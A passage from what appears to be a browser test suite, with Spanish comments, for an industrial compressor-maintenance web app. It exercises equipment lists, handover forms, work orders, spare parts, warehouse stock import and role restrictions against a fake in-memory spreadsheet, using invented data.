      const enInventario = [...document.querySelectorAll('#invm_equipo option')].filter(o => /BOMBA DE VACIO/.test(o.value)).length;
      operacionActual = 'zipaquira';
      return {
        grupos: Object.keys(grupos).join(' | '), total: nombres.length, unicos: new Set(nombres).size,
        sinGeneral: !nombres.includes('ARRANCADOR CA1') && !nombres.includes('SCA1'),
        hvd: hvd.length, soachaGeneral: _gruposEquiposParaOrden('soacha') === EQUIPOS_LISTADO_GENERAL,
        bombas: grupos['Bombas de Vacío'].join(','), enOrden: enOrden.length, enInventario,
        planBombas: _pmGruposEquipos('zipaquira2').flatMap(g => g.equipos).filter(e => /BOMBA DE VACIO/.test(e)).length,
        compresoresPlan: _pmCompresores('zipaquira2').length,
      };
    });
    check('Zipaquirá 2: su propia lista de equipos (5 grupos, 45 equipos sin repetidos, con las 14 bombas de vacío) en órdenes, inventario, Hoja de Vida y Plan (que sigue con 22 compresores); Soacha sigue con la general',
      r.grupos === 'Baja Presión | Alta Presión | Alta Presión Secadores | Baja Presión Secadores | Bombas de Vacío' && r.total === 45 && r.unicos === 45
      && r.bombas === ['IR 6', 'IR 5', 'IR 4', 'IR 7', 'IR 9', 'KAESER 7', 'IR 8', 'SULLAIR 1', 'SULLAIR 2', 'SULLAIR 3',
        'PNEUMOFORE 10', 'PNEUMOFORE 1', 'PNEUMOFORE 2', 'PNEUMOFORE 3'].map(x => 'BOMBA DE VACIO ' + x).join(',')
      && r.enOrden === 14 && r.enInventario === 14 && r.planBombas === 14 && r.compresoresPlan === 22
      && r.sinGeneral && r.hvd === 45 && r.soachaGeneral && errs.length === 0, { ...r, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // Empalme de entrega de Zipaquirá 2, de punta a punta, contra Sheets en memoria
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const ids = await p.evaluate(() => ({ ord: OPERACIONES.zipaquira2.spreadsheetId, inv: INVENTARIO_SHEETS.zipaquira2 }));
    fake.crear(ids.inv, 'Config', [['hash']]);
    // Datos de placa de prueba (inventados). Los de verdad viven en la hoja
    // de la sede, no en el código ni en las pruebas (auditoría S-10).
    const COLS_PLACA = ['Equipo', 'Fabricante', 'Modelo', 'NumeroSerie', 'PresionOperacion', 'CapacidadNominal', 'Certificacion', 'CompresorLRA',
      'RefrigeranteTipo', 'KitsMantenimiento', 'ServicioTecnicoLocal', 'Observaciones', 'Marca', 'TipoControl', 'AnioFabricacion', 'NumeroEtapas', 'PresionTrabajo', 'CapacidadCfm'];
    const placa = o => COLS_PLACA.map(c => o[c] || '');
    fake.crear(ids.ord, 'DatosPlacaEquipos', [COLS_PLACA,
      placa({ Equipo: 'Secador #1 - Hankinson', Fabricante: 'Fábrica Uno', Modelo: 'MOD-S1', NumeroSerie: 'SER-S1', PresionOperacion: '50 PSI', CapacidadNominal: '1000 SCFM @ 100 PSIG',
        Certificacion: 'CERT-PRUEBA 1', CompresorLRA: '50 A', RefrigeranteTipo: 'R-000', KitsMantenimiento: 'Kit de mantenimiento: KIT-1\nKit de servicio del dren: DREN-1', ServicioTecnicoLocal: 'Servicio de prueba' }),
      placa({ Equipo: 'Secador #2 - Hankinson', Modelo: 'MOD-S1', NumeroSerie: 'SER-S2', KitsMantenimiento: 'Kit de mantenimiento: KIT-2 (confirmar)' }),
      placa({ Equipo: 'Secador General Pneumatics', Modelo: 'MOD-GP', CompresorLRA: '70 A', Observaciones: 'Placa de prueba rayada' }),
      placa({ Equipo: 'JOY 3', Marca: 'Marca P', Modelo: 'MOD-J3', NumeroSerie: 'SER-J3', TipoControl: 'Control P', AnioFabricacion: '2001', NumeroEtapas: '2', PresionTrabajo: '48', CapacidadCfm: '5000' }),
      placa({ Equipo: 'JOY 2', Marca: 'Marca Q', Modelo: 'MOD-J2', NumeroSerie: 'SER-J2', TipoControl: 'Control Q', CapacidadCfm: '5000' }),
    ]);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const hasta = async cond => { for (let i = 0; i < 80 && !cond(); i++) await espera(100); };
      const avisos = []; window.alert = m => avisos.push(String(m)); window.confirmarAccion = async () => true;
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      renderSidebarOperaciones();
      const out = { menu: /Empalme de entrega/.test(document.getElementById('sidebarOperaciones').innerText) };
      await showPanel('empalme'); await hasta(() => document.querySelector('#empListaEquipos .emp-equipo'));
      out.lista = document.querySelectorAll('#empListaEquipos .emp-equipo').length;
      out.kpiAntes = document.querySelector('#empKpis .emp-kpi-num').textContent.replace(/\s+/g, ' ').trim();

      // 1. Ficha de recepción
      empSeleccionarEquipo('JOY 2');
      document.getElementById('empf_horometro').value = '45210';
      await empGuardarFicha();
      out.sinEstado = document.getElementById('empfMsg').textContent;
      document.getElementById('empf_estado').value = 'Operativo con fallas';
      document.querySelectorAll('.empf-doc')[0].checked = true;
      document.getElementById('empf_obs').value = 'Fuga leve en el enfriador';
      document.getElementById('empf_Identificacion').value = 'Joy TA-48 / S/N 1234 / 2004';
      document.getElementById('empf_TorreEnfriamiento').value = 'Torre 2';
      const evalFila = id => document.querySelector(`.emp-tabla-evaluacion tr[data-item="${id}"]`);
      out.itemsEvaluacion = document.querySelectorAll('.emp-tabla-evaluacion tbody tr').length;
      evalFila('aceite').querySelector('[data-campo="estado"]').value = 'Bueno';
      evalFila('vibraciones').querySelector('[data-campo="estado"]').value = 'Malo';
      evalFila('vibraciones').querySelector('[data-campo="observaciones"]').value = '7,1 mm/s en el rodamiento lado acople';
      await empGuardarFicha();
      out.fichaMsg = document.getElementById('empfMsg').textContent;
      out.kpiEvaluacion = document.querySelector('#empKpis .emp-kpi-sub').textContent;
      empSeleccionarEquipo('Secador Kaeser 1');
      out.secadorSinEvaluacion = !document.querySelector('.emp-tabla-evaluacion') && !!document.getElementById('empf_Modelo');
      empSeleccionarEquipo('JOY 2');
      out.evaluacionReabre = document.querySelector('.emp-tabla-evaluacion tr[data-item="vibraciones"] [data-campo="estado"]').value;
      out.kpiDespues = document.querySelector('#empKpis .emp-kpi-num').textContent.replace(/\s+/g, ' ').trim();
      out.chip = document.querySelector('#empListaEquipos .emp-equipo.activo .emp-chip').textContent;
      // Las fotos van arriba, debajo del nombre del equipo, y grandes y
      // completas (sin recortar) para poder leer la placa.
      _emp.fotos.push({ Equipo: 'JOY 2', DriveFileId: 'FOTO-PLACA' });
      empSeleccionarEquipo('JOY 2');
      const fotoFicha = document.querySelector('#empf_fotos .emp-foto');
      const imgFicha = fotoFicha?.querySelector('img');
      out.fotosFicha = {
        primera: document.querySelector('#empFicha .emp-seccion')?.textContent,
        ancho: Math.round(fotoFicha?.getBoundingClientRect().width || 0),
        alto: Math.round(imgFicha?.getBoundingClientRect().height || 0),
        ajuste: imgFicha && getComputedStyle(imgFicha).objectFit,
        agregar: !!document.querySelector('#empFicha .emp-foto-agregar input[type=file]'),
      };
      _emp.fotos.pop();
      // Una bomba de vacío: sin la evaluación técnica (es de compresores),
      // pero su horómetro también queda en el Plan de Mantenimiento.
      empSeleccionarEquipo('BOMBA DE VACIO IR 6');
      out.bombaSinEvaluacion = !document.querySelector('.emp-tabla-evaluacion');
      // Las bombas llevan los datos de placa de la bomba y del motor, no los de compresor (sin nada cargado, vacíos).
      out.bombaSinPlaca = !!document.getElementById('empf_Marca') && !!document.getElementById('empf_MotorPotencia')
        && !document.getElementById('empf_TipoControl') && !document.getElementById('empfPrecargados');
      // Ni la "Información del equipo" (identificación, arrancador…), que es de compresores.
      const titulosFicha = () => [...document.querySelectorAll('#empFicha .emp-seccion')].map(s => s.textContent);
      out.bombaSinInfoEquipo = !titulosFicha().includes('Información del equipo')
        && !document.getElementById('empf_Identificacion') && !document.getElementById('empf_Arrancador');
      document.getElementById('empf_estado').value = 'Operativo';
      document.getElementById('empf_horometro').value = '12800';
      await empGuardarFicha();
      out.bombaMsg = document.getElementById('empfMsg').textContent;
      out.kpiEvaluacionConBomba = document.querySelector('#empKpis .emp-kpi-sub').textContent;
      // Lo que se haya escrito ahí antes se sigue viendo (solo eso), para no perderlo.
      _empFicha('BOMBA DE VACIO IR 6').Arrancador = 'Estrella-triángulo';
      empSeleccionarEquipo('BOMBA DE VACIO IR 6');
      out.bombaInfoAnterior = titulosFicha().includes('Información del equipo')
        && document.getElementById('empf_Arrancador')?.value === 'Estrella-triángulo' && !document.getElementById('empf_Identificacion');
      delete _empFicha('BOMBA DE VACIO IR 6').Arrancador;
      // Un compresor sí la lleva.
      empSeleccionarEquipo('JOY 2');
      out.compresorConInfoEquipo = titulosFicha().includes('Información del equipo') && !!document.getElementById('empf_Identificacion');
      // Un secador: su ficha trae los datos de la hoja de vida del secador
      // (identificación, placa, eléctricos y de refrigeración, kits y
      // contactos) en vez de los campos de compresor.
      // Un compresor no lleva los campos del secador, pero sí sus datos de
      // placa del listado de equipos a recibir, ya llenos en Recepción.
      empSeleccionarEquipo('JOY 3');
      out.otroSecadorVacio = !document.getElementById('empf_RefrigeranteTipo') && !document.getElementById('empf_Fabricante');
      out.placaCompresor = ['Marca', 'Modelo', 'NumeroSerie', 'TipoControl', 'AnioFabricacion', 'NumeroEtapas', 'PresionTrabajo', 'CapacidadCfm']
        .map(c => document.getElementById('empf_' + c)?.value).join(' | ')
        + ' | ' + document.getElementById('empfPrecargados')?.closest('.emp-campos')?.previousElementSibling?.textContent;
      empSeleccionarEquipo('Secador #2 - Hankinson');
      out.secador2 = [document.getElementById('empf_Modelo').value, document.getElementById('empf_NumeroSerie').value,
        document.getElementById('empf_KitsMantenimiento').value.split(' (')[0]].join(' | ');
      // Un secador sin datos de placa cargados: la ficha va vacía y sin aviso.
      empSeleccionarEquipo('Secador Kaeser 2');
      out.kaeser2 = [document.getElementById('empf_Modelo').value, document.getElementById('empf_NumeroSerie').value, !!document.getElementById('empfPrecargados')].join(' | ');
      // Los Hankinson #1, #2 y #5 (50 PSI) van con los secadores de baja presión y el #4 (100 PSI) con los de alta.
      out.gruposSecadores = _empGruposEquipos('zipaquira2').filter(g => /Secadores/.test(g.grupo)).map(g => g.grupo + ': ' + g.equipos.filter(e => /Hankinson/.test(e)).map(e => e.match(/#\d/)[0]).join(',')).join(' | ');
      // Los SPX salieron de la lista; el General Pneumatics (50 PSI) va en baja y ya viene lleno.
      out.generalNeumatics = _empGruposEquipos('zipaquira2').filter(g => /Secadores/.test(g.grupo)).map(g => g.grupo + ': ' + g.equipos.filter(e => /SPX|General/.test(e)).join(',')).join(' | ');
      out.adsorcion = _empGruposEquipos('zipaquira2').find(g => g.equipos.includes('Secador Pneumatic Products'))?.grupo;
      // Las observaciones también se llenan con los datos de placa.
      empSeleccionarEquipo('Secador General Pneumatics');
      out.generalPneumatics = [document.getElementById('empf_Modelo').value, document.getElementById('empf_CompresorLRA').value,
        /rayada/.test(document.getElementById('empf_obs').value)].join(' | ');
      empSeleccionarEquipo('Secador #1 - Hankinson');
      out.secadorSecciones = [...document.querySelectorAll('#empFicha .emp-seccion')].map(s => s.textContent.trim()).join(' | ');
      out.secadorSinCamposCompresor = !document.getElementById('empf_Arrancador') && !document.getElementById('empf_CapacidadTipo');
      // Ya viene llena con su hoja de vida, con el aviso de revisar y guardar.
      out.secadorPrecargado = [document.getElementById('empf_Modelo').value, document.getElementById('empf_CompresorLRA').value,
        document.getElementById('empf_RefrigeranteTipo').value, document.getElementById('empf_KitsMantenimiento').value.split('\n')[0],
        !!document.getElementById('empfPrecargados')].join(' | ');
      document.getElementById('empf_estado').value = 'Operativo';
      Object.entries({ Fabricante: 'Fábrica Uno', Modelo: 'MOD-S1', NumeroSerie: 'SER-S1', PresionOperacion: '50 PSI',
        CapacidadNominal: '1000 SCFM @ 100 PSIG', Tension: '460 V', CompresorRLA: '10 A', RefrigeranteTipo: 'R-000',
        RefrigeranteCarga: '10 lb', KitsMantenimiento: 'Kit de mantenimiento KIT-1', ServicioTecnicoLocal: 'Servicio de prueba' })
        .forEach(([c, v]) => { document.getElementById('empf_' + c).value = v; });
      await empGuardarFicha();
      out.secadorMsg = document.getElementById('empfMsg').textContent;
      empSeleccionarEquipo('JOY 2');
      empSeleccionarEquipo('Secador #1 - Hankinson');
      out.secadorReabre = document.getElementById('empf_Modelo').value + ' | ' + document.getElementById('empf_RefrigeranteTipo').value
        + ' | aviso: ' + !!document.getElementById('empfPrecargados');

      // 2. Hallazgo y su orden
      empNuevoHallazgoDe('JOY 2');
      document.getElementById('emph_descripcion').value = 'Válvula de alivio sin certificar';
      document.getElementById('emph_prioridad').value = 'Alta';
      await empRegistrarHallazgo();
      await empCrearOrdenDeHallazgo(_emp.hallazgos[0].ID);
      const h = _emp.hallazgos[0];
      const o = allOrdenes.find(x => x.NumeroOrden === h.OrdenNumero) || {};
      out.hallazgo = { estado: h.Estado, orden: h.OrdenNumero, equipo: o.Equipo, tipo: o.TipoMantenimiento, prioridad: o.Prioridad, tarea: (o.tareas || [])[0]?.descripcion };
      out.botonesHallazgo = document.getElementById('empHallazgosLista').innerText;

      // 3. Repuestos
      empMostrarSubTab('repuestos');
      document.getElementById('empr_equipo').value = 'JOY 2'; empCargarRepuestosEquipo();
      const llenar = (tr, datos) => Object.entries(datos).forEach(([c, v]) => { const el = tr.querySelector(`[data-campo="${c}"]`); if (el.type === 'checkbox') el.checked = v; else el.value = v; });
      llenar(document.querySelector('#empr_tbody tr'), { codigo: 'RK-1', nombre: 'Kit de sellos', critico: true, bodega: 'Comprar' });
      hvdAgregarFilaRepuesto('empr_tbody');
      llenar(document.querySelectorAll('#empr_tbody tr')[1], { codigo: 'FA-1', nombre: 'Filtro de aceite', bodega: 'En bodega' });
      await empGuardarRepuestos();
      out.comprar = [...document.querySelectorAll('#emprConsolidado tbody tr')].map(tr => tr.cells[1].textContent).join(',');
      out.kpiRepuestos = document.querySelectorAll('#empKpis .emp-kpi-num')[2].textContent.trim();

      // 4. Bodega inicial pegada desde Excel
      empMostrarSubTab('bodega'); await hasta(() => !/Cargando/.test(document.getElementById('empbCargado').innerText));
      document.getElementById('empb_pegar').value = 'Código\tNombre\tCantidad\nFA-1\tFiltro de aceite\t4\tUnidades\t$ 85.000\tEstante 2\nGR-2\tGrasa\t1.200,5\tKg';
      empPegarBodega();
      out.filasBodega = document.querySelectorAll('#empb_tbody tr').length;
      await empCargarBodega();
      out.bodegaMsg = document.getElementById('empbMsg').textContent;
      await hasta(() => document.querySelectorAll('#empbCargado tbody tr').length);
      out.cargado = document.querySelectorAll('#empbCargado tbody tr').length;

      // 5. Acta
      out.acta = _htmlActaEmpalme('zipaquira2', await _empMovimientosBodegaInicial('zipaquira2'));

      // Operario: llena, pero no crea órdenes ni toca repuestos
      usuarioRol = 'operario';
      empRenderHallazgos();
      out.operarioCreaOrden = /Crear orden/.test(document.getElementById('empHallazgosLista').innerText);
      empCargarRepuestosEquipo();
      out.operarioRepuestosRO = [...document.querySelectorAll('#empr_tbody input[type="text"]')].every(i => i.readOnly);
      usuarioRol = 'admin';

      operacionActual = 'zipaquira'; renderSidebarOperaciones();
      out.menuZipa1 = /Empalme de entrega/.test(document.getElementById('sidebarOperaciones').innerText);
      out.avisos = avisos;
      return out;
    });
    const ficha = fake.hoja(ids.ord, 'EmpalmeRecepcion');
    const horas = fake.hoja(ids.ord, 'HorasEquipos');
    const hall = fake.hoja(ids.ord, 'EmpalmeHallazgos');
    const ordenes = fake.hoja(ids.ord, 'Ordenes');
    const rep = fake.hoja(ids.ord, 'HVDRepuestos');
    const productos = fake.hoja(ids.inv, 'Productos');
    const movs = fake.hoja(ids.inv, 'Movimientos');
    const col = (filas, nombre) => filas[0] ? filas[0].indexOf(nombre) : -1;
    const filaJoy = horas.find(f => f[0] === 'JOY 2') || [];
    check('Empalme: aparece en el menú de Zipaquirá 2 (no en Zipaquirá) y lista sus 45 equipos', r.menu && !r.menuZipa1 && r.lista === 45 && r.kpiAntes === '0 de 45', { menu: r.menu, zipa1: r.menuZipa1, lista: r.lista, kpi: r.kpiAntes });
    check('Empalme: la ficha pide el estado y guarda; el horómetro queda como hora base del compresor',
      /Elige el estado/.test(r.sinEstado) && /Ficha guardada.*Plan de Mantenimiento/.test(r.fichaMsg) && r.kpiDespues === '1 de 45' && r.chip === 'Operativo con fallas'
      && ficha.length === 4 && ficha[1][col(ficha, 'Estado')] === 'Operativo con fallas' && ficha[1][col(ficha, 'Documentacion')] === 'Manual de operación'
      && ficha[1][col(ficha, 'Identificacion')] === 'Joy TA-48 / S/N 1234 / 2004' && ficha[1][col(ficha, 'TorreEnfriamiento')] === 'Torre 2'
      && filaJoy[col(horas, 'HoraBaseInformes')] === '45210' && filaJoy[col(horas, 'HorasActuales')] === '45210',
      { sinEstado: r.sinEstado, msg: r.fichaMsg, kpi: r.kpiDespues, ficha: ficha[1], horas: filaJoy });
    const filaBomba = horas.find(f => f[0] === 'BOMBA DE VACIO IR 6') || [];
    check('Empalme: la ficha de una bomba de vacío no lleva la evaluación técnica y su horómetro también queda en el Plan',
      r.bombaSinEvaluacion && /Ficha guardada.*Plan de Mantenimiento/.test(r.bombaMsg) && /0 de 22 compresores/.test(r.kpiEvaluacionConBomba)
      && filaBomba[col(horas, 'HoraBaseInformes')] === '12800' && filaBomba[col(horas, 'HorasActuales')] === '12800',
      { msg: r.bombaMsg, kpi: r.kpiEvaluacionConBomba, horas: filaBomba });
    check('Empalme: la ficha de una bomba de vacío no lleva "Información del equipo" (solo lo que se haya escrito antes); la de un compresor sí',
      r.bombaSinInfoEquipo && r.bombaInfoAnterior && r.compresorConInfoEquipo,
      { sin: r.bombaSinInfoEquipo, anterior: r.bombaInfoAnterior, compresor: r.compresorConInfoEquipo });
    check('Empalme: las fotos van primero en la ficha, debajo del nombre, grandes y sin recortar (se lee la placa)',
      r.fotosFicha.primera === 'Fotos (placa y estado general)' && r.fotosFicha.ancho >= 250 && r.fotosFicha.alto >= 300
      && r.fotosFicha.ajuste === 'contain' && r.fotosFicha.agregar, r.fotosFicha);
    check('Empalme: los compresores traen en Recepción marca, modelo, serial, tipo de control, año, etapas, presión y capacidad del listado de equipos a recibir (las bombas, los de la bomba y su motor); se guardan y salen en el acta',
      r.placaCompresor === 'Marca P | MOD-J3 | SER-J3 | Control P | 2001 | 2 | 48 | 5000 | Recepción'
      && r.bombaSinPlaca
      && ficha[1][col(ficha, 'Marca')] === 'Marca Q' && ficha[1][col(ficha, 'Modelo')] === 'MOD-J2' && ficha[1][col(ficha, 'NumeroSerie')] === 'SER-J2'
      && ficha[1][col(ficha, 'CapacidadCfm')] === '5000' && /Tipo de control<\/th><td[^>]*>Control Q/.test(r.acta) && /Capacidad teórica \(cfm\)<\/th><td[^>]*>5000/.test(r.acta),
      { compresor: r.placaCompresor, bomba: r.bombaSinPlaca, ficha: ficha[1] });
    const filaSecador = ficha.find(f => f[0] === 'Secador #1 - Hankinson') || [];
    check('Empalme: la ficha de los secadores trae los campos de su hoja de vida (placa, eléctricos y de refrigeración, kits y contactos), llenos con los datos de placa cargados en la hoja (sin datos, vacía y sin aviso); #3, #4 y Pneumatic Products en alta presión, #1, #2, #5 y General Pneumatics en baja, sin los SPX; se guarda y sale en el acta',
      r.secadorSecciones === 'Fotos (placa y estado general) | Recepción | Identificación del equipo | Datos técnicos de placa | Datos eléctricos y de refrigeración | Historial y documentos | Repuestos | Contactos de fabricante y servicio | Operación'
      && r.secadorSinCamposCompresor && /Ficha guardada/.test(r.secadorMsg) && r.secadorReabre === 'MOD-S1 | R-000 | aviso: false'
      && r.secadorPrecargado === 'MOD-S1 | 50 A | R-000 | Kit de mantenimiento: KIT-1 | true' && r.otroSecadorVacio
      && r.secador2 === 'MOD-S1 | SER-S2 | Kit de mantenimiento: KIT-2'
      && r.kaeser2 === ' |  | false'
      && r.generalNeumatics === 'Alta Presión Secadores:  | Baja Presión Secadores: Secador General Pneumatics'
      && r.generalPneumatics === 'MOD-GP | 70 A | true'
      && r.adsorcion === 'Alta Presión Secadores'
      && r.gruposSecadores === 'Alta Presión Secadores: #3,#4 | Baja Presión Secadores: #1,#2,#5'
      && filaSecador[col(ficha, 'CompresorLRA')] === '50 A' && filaSecador[col(ficha, 'Certificacion')] === 'CERT-PRUEBA 1'
      && filaSecador[col(ficha, 'Modelo')] === 'MOD-S1' && filaSecador[col(ficha, 'NumeroSerie')] === 'SER-S1'
      && filaSecador[col(ficha, 'CompresorRLA')] === '10 A' && filaSecador[col(ficha, 'KitsMantenimiento')] === 'Kit de mantenimiento KIT-1'
      && /Refrigerante: tipo<\/th><td[^>]*>R-000/.test(r.acta) && /Servicio técnico local/.test(r.acta) && /1000 SCFM @ 100 PSIG/.test(r.acta),
      { secciones: r.secadorSecciones, sinCompresor: r.secadorSinCamposCompresor, msg: r.secadorMsg, reabre: r.secadorReabre, precargado: r.secadorPrecargado, otro: r.otroSecadorVacio, secador2: r.secador2, kaeser2: r.kaeser2, generalNeumatics: r.generalNeumatics, generalPneumatics: r.generalPneumatics, adsorcion: r.adsorcion, grupos: r.gruposSecadores, fila: filaSecador });
    const evaluacion = fake.hoja(ids.ord, 'EmpalmeEvaluacion');
    const filaVib = evaluacion.find(f => f[0] === 'JOY 2|vibraciones') || [];
    check('Empalme: la evaluación técnica (11 ítems) va solo en los compresores y guarda estado y observaciones',
      r.itemsEvaluacion === 11 && evaluacion.length === 3 && filaVib[col(evaluacion, 'Estado')] === 'Malo'
      && filaVib[col(evaluacion, 'Observaciones')] === '7,1 mm/s en el rodamiento lado acople'
      && r.secadorSinEvaluacion && r.evaluacionReabre === 'Malo' && /Evaluación técnica completa: 0 de 22 compresores/.test(r.kpiEvaluacion),
      { items: r.itemsEvaluacion, evaluacion, secador: r.secadorSinEvaluacion, reabre: r.evaluacionReabre, kpi: r.kpiEvaluacion });
    check('Empalme: un hallazgo se vuelve orden correctiva con el hallazgo como tarea',
      r.hallazgo.estado === 'En orden' && /^OT-/.test(r.hallazgo.orden) && r.hallazgo.equipo === 'JOY 2' && r.hallazgo.tipo === 'Correctivo' && r.hallazgo.prioridad === 'Alta'
      && r.hallazgo.tarea === 'Válvula de alivio sin certificar' && ordenes.some(f => f.includes(r.hallazgo.orden))
      && hall[1] && hall[1][col(hall, 'OrdenNumero')] === r.hallazgo.orden && !/Crear orden/.test(r.botonesHallazgo),
      { hallazgo: r.hallazgo, filaHallazgo: hall[1] });
    check('Empalme: repuestos con crítico y bodega; la lista de compras trae solo lo que hay que comprar',
      r.comprar === 'RK-1' && r.kpiRepuestos === '1' && rep.length === 3 && rep[1][col(rep, 'Critico')] === 'SI' && rep[1][col(rep, 'Bodega')] === 'Comprar',
      { comprar: r.comprar, kpi: r.kpiRepuestos, rep });
    const movGrasa = movs.find(f => f[0] === 'GR-2') || [];
    check('Empalme: la bodega pegada desde Excel entra al inventario como inventario inicial (cantidades y precios en formato colombiano)',
      r.filasBodega === 2 && /2 productos cargados.*2 nuevos/.test(r.bodegaMsg) && r.cargado === 2 && productos.length === 3
      && movs.length === 3 && movGrasa[3] === '1200.5' && movGrasa[8] === 'Inventario inicial — empalme de entrega'
      && (movs.find(f => f[0] === 'FA-1') || [])[10] === '85000',
      { msg: r.bodegaMsg, filas: r.filasBodega, cargado: r.cargado, productos, movs });
    check('Empalme: el acta trae equipos, horómetro, hallazgos, compras, bodega y firmas',
      /Acta de empalme de entrega — CO O-I ZIPAQUIRA 2/.test(r.acta) && /JOY 2/.test(r.acta) && /45\.210 h/.test(r.acta)
      && /Válvula de alivio sin certificar/.test(r.acta) && /Kit de sellos/.test(r.acta) && /GRASA/.test(r.acta) && /<b>Entrega<\/b>/.test(r.acta) && /<b>Recibe<\/b>/.test(r.acta)
      && /Detalle por equipo/.test(r.acta) && /Torre de enfriamiento a la que está conectado/.test(r.acta) && /Medición de vibraciones/.test(r.acta) && /7,1 mm\/s/.test(r.acta),
      r.acta.length);
    check('Empalme: el operario no crea órdenes ni edita repuestos', !r.operarioCreaOrden && r.operarioRepuestosRO, r);
    check('Empalme: sin errores de JS ni avisos de error', errs.length === 0 && r.avisos.length === 0, { errs: errs.slice(0, 2), avisos: r.avisos });
    await ctx.close();
  }
  {
    // Auditoría S-10: los datos de placa (seriales, kits, contactos) ya no
    // van en el código: viven en la pestaña DatosPlacaEquipos de la hoja de
    // la sede, y un admin los carga desde un archivo. Cargar actualiza los
    // equipos del archivo y deja los demás como estaban; un equipo repetido
    // junta sus datos; uno que no está en la lista no se carga. Las bombas de
    // vacío llevan los datos de placa de la bomba y de su motor. Todo con
    // datos inventados.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const ids = await p.evaluate(() => ({ ord: OPERACIONES.zipaquira2.spreadsheetId, inv: INVENTARIO_SHEETS.zipaquira2 }));
    fake.crear(ids.inv, 'Config', [['hash']]);
    fake.crear(ids.ord, 'DatosPlacaEquipos', [['Equipo', 'Modelo'], ['Secador #1 - Hankinson', 'MOD-VIEJO']]);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const hasta = async cond => { for (let i = 0; i < 80 && !cond(); i++) await espera(100); };
      const avisos = []; window.alert = m => avisos.push(String(m));
      const preguntas = []; window.confirmarAccion = async o => { preguntas.push(o.titulo + ' ' + o.texto); return true; };
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      await showPanel('empalme'); await hasta(() => document.querySelector('#empListaEquipos .emp-equipo'));
      const out = { sinDatosEnCodigo: typeof EMPALME_DATOS_FIJOS === 'undefined', resumenAntes: document.getElementById('empdpResumen').textContent };
      empSeleccionarEquipo('Secador #1 - Hankinson');
      out.viejo = document.getElementById('empf_Modelo').value;
      const cargar = async (texto, nombre = 'placa.csv') => { await empCargarDatosPlaca({ files: [new File([texto], nombre)], value: 'x' }); return document.getElementById('empdpMsg').textContent; };
      // Títulos como en la ficha (con tildes y paréntesis), un valor de varias
      // líneas, un equipo repetido y uno que no existe.
      out.msg = await cargar('Equipo;Modelo;Número de serie;Kits de mantenimiento (referencia del fabricante)\r\n'
        + 'Secador Kaeser 2;MOD-K2;SER-K2;\r\nEquipo Inventado;X;Y;\r\nSecador Kaeser 2;;;"Kit A\nKit B"\r\nJOY 3;MOD-J3;;\r\n');
      out.pregunta = preguntas[0] || '';
      out.resumen = document.getElementById('empdpResumen').textContent;
      empSeleccionarEquipo('Secador Kaeser 2');
      out.kaeser2 = [document.getElementById('empf_Modelo').value, document.getElementById('empf_NumeroSerie').value,
        document.getElementById('empf_KitsMantenimiento').value, !!document.getElementById('empfPrecargados')].join(' | ');
      empSeleccionarEquipo('Secador #1 - Hankinson');
      out.reemplazado = document.getElementById('empf_Modelo').value;
      // Una bomba de vacío: sus datos de placa (bomba y motor) en dos secciones, llenos con lo cargado.
      out.bombaMsg = await cargar('Equipo;Marca;Serial;TamanoBomba;Presión de descarga;MotorMarca;Potencia (HP);Tensión (V);MotorRodamientoDE\r\n'
        + 'BOMBA DE VACIO IR 5;Marca Prueba;SER-B5;10X5;9.5 psia;Motores Prueba;40;440;RODA-1\r\n');
      empSeleccionarEquipo('BOMBA DE VACIO IR 5');
      const valor = c => document.getElementById('empf_' + c)?.value;
      out.bomba = { secciones: [...document.querySelectorAll('#empFicha .emp-seccion')].map(x => x.textContent.trim()).join(' | '),
        valores: ['Marca', 'NumeroSerie', 'TamanoBomba', 'PresionDescarga', 'MotorMarca', 'MotorPotencia', 'MotorTension', 'MotorRodamientoDE'].map(valor).join(','),
        aviso: !!document.getElementById('empfPrecargados'), sinCapacidadCfm: !document.getElementById('empf_CapacidadCfm') };
      empSeleccionarEquipo('JOY 3');
      out.compresor = !!document.getElementById('empf_CapacidadCfm') && !document.getElementById('empf_MotorPotencia');
      // El formato trae una fila por equipo de la sede, con lo cargado.
      let csv = '';
      const crear = URL.createObjectURL;
      URL.createObjectURL = blob => { blob.text().then(t => { csv = t; }); return 'blob:prueba'; };
      empFormatoDatosPlaca();
      await espera(100);
      URL.createObjectURL = crear;
      const lineas = csv.split('\r\n');
      out.formato = { titulos: lineas[0], filas: lineas.length - 1, equipos: _empEquiposSede('zipaquira2').length,
        kaeser2: csv.slice(csv.indexOf('Secador Kaeser 2;'), csv.indexOf('Secador Kaeser 2;') + 400) };
      // Sin la columna Equipo, no carga nada.
      out.sinTitulos = await cargar('Modelo;Serie\r\nMOD;SER\r\n');
      // Un operario no puede cargar.
      usuarioRol = 'operario';
      out.operario = await cargar('Equipo;Modelo\r\nJOY 3;OTRO\r\n');
      out.avisos = avisos.join(' | ');
      usuarioRol = 'admin';
      return out;
    });
    const hoja = fake.hoja(ids.ord, 'DatosPlacaEquipos');
    const col = n => hoja[0].indexOf(n);
    const k2 = hoja.find(f => f[0] === 'Secador Kaeser 2') || [];
    const b5 = hoja.find(f => f[0] === 'BOMBA DE VACIO IR 5') || [];
    check('Auditoría S-10: los datos de placa ya no están en el código; la ficha se llena con los de la hoja de la sede',
      r.sinDatosEnCodigo && r.viejo === 'MOD-VIEJO' && /1 equipo/.test(r.resumenAntes), { sin: r.sinDatosEnCodigo, viejo: r.viejo, resumen: r.resumenAntes });
    check('Auditoría S-10: un admin carga los datos de placa desde un archivo (títulos como en la ficha, varias líneas, repetidos juntos, los que no están en la lista no entran); los equipos que no vienen en el archivo quedan como estaban',
